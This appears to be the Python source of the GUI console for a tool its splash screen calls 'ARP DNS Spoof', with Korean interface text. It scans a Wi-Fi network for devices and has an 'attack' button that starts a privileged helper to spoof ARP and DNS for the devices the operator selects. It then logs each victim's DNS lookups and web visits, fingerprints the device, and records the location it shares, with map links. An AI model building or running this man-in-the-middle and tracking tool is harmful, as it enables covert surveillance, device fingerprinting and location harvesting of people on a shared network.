"""One-screen operator console for the selected-device hotspot lab."""

from __future__ import annotations

from dataclasses import asdict
from pathlib import Path
import html
import json
import re
import signal
import subprocess
import sys
import time

import psutil
from PyQt5.QtCore import QProcess, QTimer, Qt
from PyQt5.QtWidgets import (QAbstractItemView, QApplication, QHBoxLayout, QLabel,
    QCheckBox, QDialog, QLineEdit, QMainWindow, QMessageBox, QPushButton, QTableWidget, QTableWidgetItem,
    QTextBrowser, QVBoxLayout, QWidget)

from discovery import Device, DiscoveryError, Topology, discover_topology, scan_devices
from event_monitor import Event, EventMonitor, google_maps_url
from ipv6_runtime import Ipv6Lease
from services import ServiceManager, find_existing_services


ROOT = Path(__file__).resolve().parent
TEMPLATE = ROOT / "site/nearyou"
LOGS = ROOT / "logs"
STATE = Path.home() / ".local/state/hotspot-lab-gui"


class MainWindow(QMainWindow):
    def __init__(self, auto_scan: bool = True, start_helper: bool = True):
        super().__init__()
        self.setWindowTitle("Hotspot Lab")
        self.resize(1060, 750)
        self.topology: Topology | None = None
        self.devices: list[Device] = []
        self.helper_ready = False
        self.running = False
        self.starting = False
        self.stopping = False
        self.active_target_keys: set[str] = set()
        self.pending_target_keys: set[str] | None = None
        self.helper: QProcess | None = None
        self.helper_buffer = b""
        self.services = ServiceManager(STATE)
        self.device_info: dict[str, dict] = {}
        self.last_location: dict[str, dict] = {}
        self.location_shared: set[str] = set()
        self.dns_seen: set[str] = set()
        self.web_seen: set[str] = set()
        self.events = EventMonitor(STATE, LOGS)
        self.ipv6_lease = Ipv6Lease()
        self.local_ipv6 = ""
        self.source_aliases: dict[str, str] = {}
        self.known_ipv6_path = STATE / "known_ipv6.json"
        self.last_health_check = 0.0
        self.external_spoofers = False

        central = QWidget()
        self.setCentralWidget(central)
        layout = QVBoxLayout(central)
        self.topology_label = QLabel("Wi-Fi와 게이트웨이 확인 전")
        layout.addWidget(self.topology_label)
        controls = QHBoxLayout()
        controls.addWidget(QLabel("도메인"))
        self.domain_input = QLineEdit("test.com")
        controls.addWidget(self.domain_input)
        self.refresh_button = QPushButton("게이트웨이 확인 · 기기 탐색")
        self.refresh_button.clicked.connect(self.refresh)
        controls.addWidget(self.refresh_button)
        self.select_all = QCheckBox("전체 선택")
        self.select_all.stateChanged.connect(self.set_all_checked)
        controls.addWidget(self.select_all)
        layout.addLayout(controls)
        self.devices_table = QTableWidget(0, 8)
        self.devices_table.setHorizontalHeaderLabels(["IPv4", "MAC", "IPv6", "선택 / 상태", "DNS 관측", "웹 접속", "위치 공유", "기기 정보"])
        self.devices_table.setSelectionBehavior(QAbstractItemView.SelectRows)
        self.devices_table.setSelectionMode(QAbstractItemView.ExtendedSelection)
        self.devices_table.setEditTriggers(QAbstractItemView.NoEditTriggers)
        self.devices_table.horizontalHeader().setStretchLastSection(True)
        self.devices_table.itemChanged.connect(self.update_actions)
        layout.addWidget(self.devices_table)
        actions = QHBoxLayout()
        self.start_button = QPushButton("공격")
        self.start_button.clicked.connect(self.start_lab)
        actions.addWidget(self.start_button)
        self.stop_button = QPushButton("중지")
        self.stop_button.clicked.connect(self.stop_lab)
        actions.addWidget(self.stop_button)
        layout.addLayout(actions)
        self.status_label = QLabel("서비스: 대기 | 인증: 대기")
        layout.addWidget(self.status_label)
        self.log = QTextBrowser()
        self.log.setReadOnly(True)
        self.log.setOpenExternalLinks(True)
        layout.addWidget(self.log)
        self.update_actions()
        self.timer = QTimer(self)
        self.timer.timeout.connect(self.poll_logs)
        self.timer.start(1500)
        if start_helper:
            self.launch_helper()
        if auto_scan:
            QTimer.singleShot(0, self.refresh)

    def append(self, message: str) -> None:
        marker = "Google 지도: "
        if marker in message:
            before, url = message.split(marker, 1)
            if re.fullmatch(r"https://www\.google\.com/maps/search/\?api=1&query=[0-9A-Fa-f.%,+\-]+", url):
                safe_url = html.escape(url, quote=True)
                self.log.append(html.escape(before).replace("\n", "<br>") +
                                f'Google 지도: <a href="{safe_url}" style="color:#70b3ff">{safe_url}</a>')
                return
        self.log.append(html.escape(message).replace("\n", "<br>"))

    def launch_helper(self) -> None:
        self.helper = QProcess(self)
        self.helper.setProcessChannelMode(QProcess.SeparateChannels)
        self.helper.readyReadStandardOutput.connect(self.read_helper)
        self.helper.readyReadStandardError.connect(lambda: self.append(bytes(self.helper.readAllStandardError()).decode(errors="replace")))
        self.helper.finished.connect(lambda: self.helper_finished())
        self.helper.start("pkexec", [sys.executable, str(ROOT / "helper.py")])
        self.append("관리 권한 인증 요청 중…")

    def helper_finished(self) -> None:
        self.helper_ready = False
        self.running = False
        self.starting = False
        self.stopping = False
        self.active_target_keys.clear()
        self.pending_target_keys = None
        self.services.stop()
        self.restore_ipv6()
        self.append("네트워크 헬퍼가 종료되었습니다.")
        self.update_evidence()
        self.update_actions()

    def read_helper(self) -> None:
        self.helper_buffer += bytes(self.helper.readAllStandardOutput())
        while b"\n" in self.helper_buffer:
            line, self.helper_buffer = self.helper_buffer.split(b"\n", 1)
            try:
                reply = json.loads(line)
            except ValueError:
                self.append(line.decode(errors="replace"))
                continue
            self.handle_helper_reply(reply)

    def handle_helper_reply(self, reply: dict) -> None:
        if reply.get("event") == "ready":
            self.helper_ready = True
            self.append("관리 권한 준비됨")
        elif not reply.get("ok"):
            self.running = bool(reply.get("active", False))
            self.starting = False
            self.stopping = False
            self.pending_target_keys = None
            if not self.running:
                self.active_target_keys.clear()
                self.services.stop()
                self.restore_ipv6()
            self.append("오류: " + str(reply.get("error")))
        elif "active" in reply:
            self.running = bool(reply["active"])
            self.starting = False
            self.stopping = False
            if self.running and self.pending_target_keys is not None:
                self.active_target_keys = self.pending_target_keys
            self.pending_target_keys = None
            self.append("공격 대상 적용 완료" if self.running else "중지 완료")
            if not self.running:
                self.active_target_keys.clear()
                self.services.stop()
                self.restore_ipv6()
                self.dns_seen.clear()
                self.web_seen.clear()
                self.device_info.clear()
                self.last_location.clear()
                self.location_shared.clear()
                self.update_evidence()
        self.update_evidence()
        self.update_actions()

    def refresh(self) -> None:
        try:
            topology = discover_topology()
            try:
                self.local_ipv6 = self.ipv6_lease.ensure_enabled(topology.interface)
            except (OSError, ValueError, subprocess.CalledProcessError) as exc:
                self.local_ipv6 = ""
                self.append(f"IPv6 탐색 준비 실패: {exc}")
            ipv6_label = f"  |  내 IPv6 {self.local_ipv6}" if self.local_ipv6 else ""
            self.topology_label.setText(f"Wi-Fi {topology.interface}  |  게이트웨이 {topology.gateway}  |  내 IP {topology.local_ipv4}{ipv6_label}  |  탐색 범위 {topology.network}")
            known_ipv6 = self.load_known_ipv6()
            devices = scan_devices(topology, known_ipv6=known_ipv6)
            self.set_scan(topology, devices)
            self.append(f"탐색 완료: 관측된 기기 {len(devices)}대")
            missing_ipv6 = set(known_ipv6) - {device.ipv6 for device in devices}
            if missing_ipv6:
                self.append("이전에 발견한 IPv6 기기가 응답하지 않습니다. 기기 화면을 켠 뒤 다시 탐색하세요.")
        except (DiscoveryError, OSError, ValueError) as exc:
            self.topology = None
            self.devices = []
            self.devices_table.setRowCount(0)
            self.topology_label.setText(f"Wi-Fi/게이트웨이 오류: {exc}")
            self.append(str(exc))
        self.update_actions()

    def set_scan(self, topology: Topology, devices: list[Device]) -> None:
        previously_checked = {device.key for device in self.selected_devices()}
        self.topology = topology
        self.devices = devices
        self.remember_ipv6(devices)
        self.devices_table.blockSignals(True)
        self.devices_table.setRowCount(len(devices))
        for row, device in enumerate(devices):
            values = [device.ipv4 or "IPv6 전용", device.mac or "미관측", device.ipv6 or "IPv4만 관측",
                      "평시" if device.selectable else "게이트웨이/내 PC", "대기", "대기", "대기"]
            for col, value in enumerate(values):
                item = QTableWidgetItem(value)
                if not device.selectable:
                    item.setFlags(item.flags() & ~Qt.ItemIsSelectable)
                elif col == 3:
                    item.setFlags(item.flags() | Qt.ItemIsUserCheckable)
                    item.setCheckState(Qt.Checked if device.key in previously_checked else Qt.Unchecked)
                self.devices_table.setItem(row, col, item)
            button = QPushButton("정보 보기")
            button.clicked.connect(lambda _checked=False, ip=device.key: self.show_device_info(ip))
            self.devices_table.setCellWidget(row, 7, button)
        self.devices_table.blockSignals(False)
        self.update_evidence()
        self.update_actions()

    def load_known_ipv6(self) -> tuple[str, ...]:
        try:
            entries = json.loads(self.known_ipv6_path.read_text())
            fresh = [(address, stamp) for address, stamp in entries.items()
                     if isinstance(stamp, (int, float)) and time.time() - stamp < 3600]
            return tuple(address for address, _ in sorted(fresh, key=lambda item: item[1], reverse=True)[:10])
        except (OSError, ValueError, AttributeError):
            return ()

    def remember_ipv6(self, devices: list[Device]) -> None:
        try:
            saved = json.loads(self.known_ipv6_path.read_text())
            entries = {address: stamp for address, stamp in saved.items()
                       if isinstance(stamp, (int, float)) and time.time() - stamp < 3600}
        except (OSError, ValueError, AttributeError):
            entries = {}
        entries.update({device.ipv6: time.time() for device in devices if device.selectable and device.ipv6})
        if entries:
            try:
                self.known_ipv6_path.parent.mkdir(parents=True, exist_ok=True)
                recent = sorted(entries.items(), key=lambda item: item[1], reverse=True)[:10]
                self.known_ipv6_path.write_text(json.dumps(dict(recent)))
            except OSError:
                pass

    def selected_devices(self) -> list[Device]:
        return [device for row, device in enumerate(self.devices)
                if device.selectable and (item := self.devices_table.item(row, 3))
                and item.checkState() == Qt.Checked]

    def set_all_checked(self, state: int) -> None:
        self.devices_table.blockSignals(True)
        for row, device in enumerate(self.devices):
            if device.selectable and (item := self.devices_table.item(row, 3)):
                item.setCheckState(Qt.Checked if state == Qt.Checked else Qt.Unchecked)
        self.devices_table.blockSignals(False)
        self.update_actions()

    def start_payload(self) -> dict:
        selected = self.selected_devices()
        if not self.local_ipv6 and any(not device.ipv4 for device in selected):
            raise RuntimeError("IPv6 전용 기기를 선택했지만 현재 Wi-Fi가 사용 가능한 IPv6 주소를 제공하지 않습니다")
        targets = []
        for device in selected:
            target = asdict(device)
            if not self.local_ipv6:
                target["ipv6"] = ""
            targets.append(target)
        return {"command": "replace" if self.running else "start",
                "domain": self.domain_input.text().strip().lower(),
                "topology": asdict(self.topology),
                "targets": targets}

    def external_spoofing_active(self) -> bool:
        for process in psutil.process_iter(["name"]):
            try:
                if process.info["name"] in ("arpspoof", "bettercap"):
                    return True
            except (psutil.NoSuchProcess, psutil.AccessDenied):
                pass
        return False

    def update_actions(self) -> None:
        self.external_spoofers = self.external_spoofing_active() if self.helper_ready and not self.running else False
        checked_keys = {device.key for device in self.selected_devices()}
        selectable_keys = {device.key for device in self.devices if device.selectable}
        self.select_all.blockSignals(True)
        self.select_all.setEnabled(bool(selectable_keys))
        self.select_all.setChecked(bool(selectable_keys and checked_keys == selectable_keys))
        self.select_all.blockSignals(False)
        self.start_button.setEnabled(bool(self.topology and checked_keys and self.helper_ready
                                          and checked_keys != self.active_target_keys
                                          and not self.starting and not self.stopping and not self.external_spoofers))
        self.stop_button.setEnabled(bool((self.running or self.starting or self.ipv6_lease.changed) and not self.stopping))
        self.domain_input.setEnabled(not self.running and not self.starting)
        existing = find_existing_services() if self.topology and not (self.running or self.starting) else {}
        warning = " | 기존 스푸핑 프로세스 실행 중" if self.external_spoofers else ""
        mode = "공격 중" if self.running else "평시"
        self.status_label.setText(f"상태: {mode} | 서비스: {existing or self.services.status()} | 인증: {'준비' if self.helper_ready else '대기'}{warning}")

    def start_lab(self) -> None:
        if not self.start_button.isEnabled() or self.helper is None:
            return
        if not self.domain_input.text().strip():
            QMessageBox.warning(self, "도메인", "도메인을 입력하세요.")
            return
        self.pending_target_keys = {device.key for device in self.selected_devices()}
        if self.running:
            try:
                payload = self.start_payload()
            except RuntimeError as exc:
                self.pending_target_keys = None
                self.append(f"대상 변경 실패: {exc}")
                return
            self.starting = True
            self.append("공격 대상 변경 중: " + ", ".join(self.pending_target_keys))
            self.update_actions()
            self.helper.write((json.dumps(payload) + "\n").encode())
            self.helper.waitForBytesWritten(1000)
            return
        self.events.reset_session()
        self.dns_seen.clear()
        self.web_seen.clear()
        self.device_info.clear()
        self.last_location.clear()
        self.location_shared.clear()
        self.update_evidence()
        self.append("공격 준비: " + ", ".join(self.pending_target_keys))
        try:
            self.starting = True
            self.update_actions()
            self.local_ipv6 = self.ipv6_lease.ensure_enabled(self.topology.interface)
            payload = self.start_payload()
            if not self.local_ipv6 and any(device.ipv6 for device in self.selected_devices()):
                self.append("Wi-Fi에 IPv6 주소가 없어 IPv4가 있는 기기는 IPv4만 사용합니다.")
            self.services.start(self.domain_input.text().strip().lower(), TEMPLATE,
                                self.topology.local_ipv4, self.topology.gateway, self.topology.interface,
                                local_ipv6=self.local_ipv6)
        except Exception as exc:
            self.starting = False
            self.pending_target_keys = None
            self.services.stop()
            self.restore_ipv6()
            self.append(f"서비스 시작 실패: {exc}")
            self.update_actions()
            return
        self.helper.write((json.dumps(payload) + "\n").encode())
        self.helper.waitForBytesWritten(1000)
        self.update_actions()

    def stop_lab(self) -> None:
        if self.stopping:
            return
        self.stopping = True
        self.append("중지 중")
        self.update_actions()
        if self.helper and self.helper.state() == QProcess.Running:
            self.helper.write(b'{"command":"stop"}\n')
            self.helper.waitForBytesWritten(1000)
        else:
            self.services.stop()
            self.restore_ipv6()
            self.running = False
            self.stopping = False
            self.active_target_keys.clear()
            self.pending_target_keys = None
            self.append("중지 완료")
            self.update_evidence()
            self.update_actions()

    def show_device_info(self, ipv4: str) -> None:
        data = self.device_info.get(ipv4)
        if not data:
            return
        fields = (("OS", "os"), ("플랫폼", "platform"), ("브라우저", "browser"),
                  ("CPU 코어", "cores"), ("RAM", "ram"), ("GPU", "render"),
                  ("가로", "wd"), ("세로", "ht"))
        lines = [f"주소: {ipv4}"] + [f"{label}: {data[key]}" for label, key in fields if data.get(key)]
        content = "<br>".join(html.escape(str(line)) for line in lines)
        location = self.last_location.get(ipv4)
        if location:
            url = google_maps_url(location.get("lat"), location.get("lon"))
            if url:
                content += ("<br><br>마지막 공유 위치: "
                            f'<a href="{html.escape(url, quote=True)}">Google 지도에서 보기</a>')
        dialog = QDialog(self)
        dialog.setWindowTitle("기기 정보")
        dialog.resize(440, 280)
        layout = QVBoxLayout(dialog)
        details = QTextBrowser(dialog)
        details.setOpenExternalLinks(True)
        details.setHtml(content)
        layout.addWidget(details)
        close_button = QPushButton("닫기", dialog)
        close_button.clicked.connect(dialog.accept)
        layout.addWidget(close_button)
        dialog.exec_()

    def update_evidence(self) -> None:
        for row, device in enumerate(self.devices):
            key = device.key
            role = self.devices_table.item(row, 3)
            if role and device.selectable:
                role.setText("공격 중" if key in self.active_target_keys else "평시")
            for col, seen in ((4, self.dns_seen), (5, self.web_seen), (6, self.location_shared)):
                item = self.devices_table.item(row, col)
                if item:
                    item.setText("확인" if key in seen else "대기")
            button = self.devices_table.cellWidget(row, 7)
            if button:
                button.setEnabled(key in self.device_info)

    def handle_event(self, event: Event) -> None:
        key = self.source_aliases.get(event.ipv4, event.ipv4)
        if event.kind == "dns":
            self.dns_seen.add(key)
        elif event.kind == "web":
            self.web_seen.add(key)
        elif event.kind == "seeker_info" and event.payload:
            self.device_info[key] = event.payload
        elif event.kind == "seeker_location" and event.payload and event.payload.get("status") == "success":
            self.location_shared.add(key)
            self.last_location[key] = event.payload
        self.append(event.message)
        self.update_evidence()

    def ipv6_aliases(self) -> dict[str, str]:
        if not self.topology or not any(device.ipv6 for device in self.devices):
            return {}
        try:
            result = subprocess.run(["ip", "-j", "-6", "neigh", "show", "dev", self.topology.interface],
                                    capture_output=True, text=True, check=True, timeout=2)
            by_mac = {device.mac.lower(): device.key for device in self.devices if device.mac}
            return {item["dst"]: by_mac[item["lladdr"].lower()] for item in json.loads(result.stdout)
                    if item.get("lladdr", "").lower() in by_mac}
        except (OSError, ValueError, KeyError, subprocess.CalledProcessError):
            return {}

    def restore_ipv6(self) -> None:
        try:
            self.ipv6_lease.restore()
            if not self.ipv6_lease.changed:
                self.local_ipv6 = ""
        except (OSError, subprocess.CalledProcessError) as exc:
            self.append(f"IPv6 설정 복구 실패: {exc}")

    def poll_logs(self) -> None:
        if self.running and not self.stopping and self.topology and time.monotonic() - self.last_health_check > 15:
            self.last_health_check = time.monotonic()
            failed = self.services.health(self.domain_input.text().strip().lower(), self.topology.local_ipv4)
            if failed:
                self.append(f"서비스 응답 실패: {failed}; 네트워크 설정을 중지합니다.")
                self.stop_lab()
        self.source_aliases = self.ipv6_aliases()
        for event in self.events.poll(self.devices if self.running else [], self.domain_input.text().strip().lower(),
                                      self.topology.local_ipv4 if self.topology else "", self.local_ipv6,
                                      self.source_aliases):
            self.handle_event(event)

    def closeEvent(self, event) -> None:
        if self.helper and self.helper.state() == QProcess.Running:
            self.helper.write(b'{"command":"stop"}\n')
            self.helper.waitForBytesWritten(1000)
            self.helper.closeWriteChannel()
            self.helper.waitForFinished(15000)
            if self.helper.state() == QProcess.Running:
                self.helper.terminate()
                self.helper.waitForFinished(15000)
            if self.helper.state() == QProcess.Running:
                self.append("종료 실패: 관리 프로세스가 아직 실행 중입니다.")
                event.ignore()
                return
        self.services.stop()
        self.restore_ipv6()
        super().closeEvent(event)


def main() -> int:
    app = QApplication(sys.argv)
    splash = QWidget()
    splash.setWindowTitle("ARP DNS Spoof")
    splash.setFixedSize(540, 260)
    splash.setStyleSheet("background: #161d2b; color: #f5f7fb;")
    splash_layout = QVBoxLayout(splash)
    splash_layout.setAlignment(Qt.AlignCenter)
    title = QLabel("ARP DNS Spoof")
    title.setAlignment(Qt.AlignCenter)
    title.setStyleSheet("font-size: 32px; font-weight: 700; letter-spacing: 2px;")
    splash_layout.addWidget(title)
    subtitle = QLabel("핫스팟 연결과 기기 탐색을 준비하고 있습니다…")
    subtitle.setAlignment(Qt.AlignCenter)
    subtitle.setStyleSheet("font-size: 14px; color: #aab8cc; margin-top: 12px;")
    splash_layout.addWidget(subtitle)
    splash.show()
    app.processEvents()

    window = MainWindow(auto_scan=False)
    def graceful_shutdown(_signal, _frame):
        QTimer.singleShot(0, window.close)
    signal.signal(signal.SIGTERM, graceful_shutdown)
    signal.signal(signal.SIGINT, graceful_shutdown)
    def finish_startup():
        try:
            window.refresh()
        finally:
            window.show()
            splash.close()
    QTimer.singleShot(0, finish_startup)
    try:
        return app.exec_()
    finally:
        if window.helper and window.helper.state() == QProcess.Running:
            window.helper.terminate()
            window.helper.waitForFinished(15000)
        window.services.stop()
        window.restore_ipv6()


if __name__ == "__main__":
    raise SystemExit(main())
